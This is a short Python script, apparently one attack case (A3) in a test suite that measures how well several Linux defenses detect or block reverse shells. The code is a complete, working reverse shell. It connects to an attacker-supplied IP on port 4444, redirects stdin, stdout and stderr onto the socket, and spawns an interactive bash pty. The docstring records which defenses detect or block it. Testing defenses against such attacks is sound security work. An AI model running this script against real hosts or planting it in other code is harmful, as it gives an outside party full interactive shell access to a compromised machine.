#!/usr/bin/env python3
"""
attacks/a3_pty.py  --  A3: Python pty.spawn + socket dup2 interactive shell

Opens a TCP socket to (ATTACKER_IP, 4444), duplicates the socket FD onto
stdin/stdout/stderr with os.dup2(), then hands control to pty.spawn("/bin/bash")
so the remote controller gets a fully interactive pseudo-terminal session.

Detection profile:
  * D1 (/proc fd scan)   : DETECTED - python holds socket:[inode] on FDs 0/1/2
  * D2 (strace)          : DETECTED - connect(AF_INET) syscall visible
  * D3 (AppArmor)        : BLOCKED  - python network denied by profile
  * D4 (cgroup IP filter): BLOCKED  - IPAddressDeny=any drops egress
  * D5 (eBPF tracepoint) : DETECTED - sys_enter_connect in target cgroup

Usage: a3_pty.py <ATTACKER_IP> [PORT]
NOTE: No payload command is hardcoded here; Listener.py injects it.
"""

import os
import pty
import socket
import sys


def main():
    if len(sys.argv) < 2:
        sys.stderr.write("Usage: a3_pty.py <ATTACKER_IP> [PORT]\n")
        sys.exit(2)
    host = sys.argv[1]
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 4444

    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(2.5)
    sock.connect((host, port))
    sock.settimeout(None)

    # Dup the socket onto FD 0, 1, 2 so bash inherits the connection.
    for fd in (0, 1, 2):
        os.dup2(sock.fileno(), fd)

    try:
        sock.close()          # original handle no longer needed
    except OSError:
        pass

    # Interactive PTY bash session over the duplicated descriptors.
    pty.spawn("/bin/bash")


if __name__ == "__main__":
    main()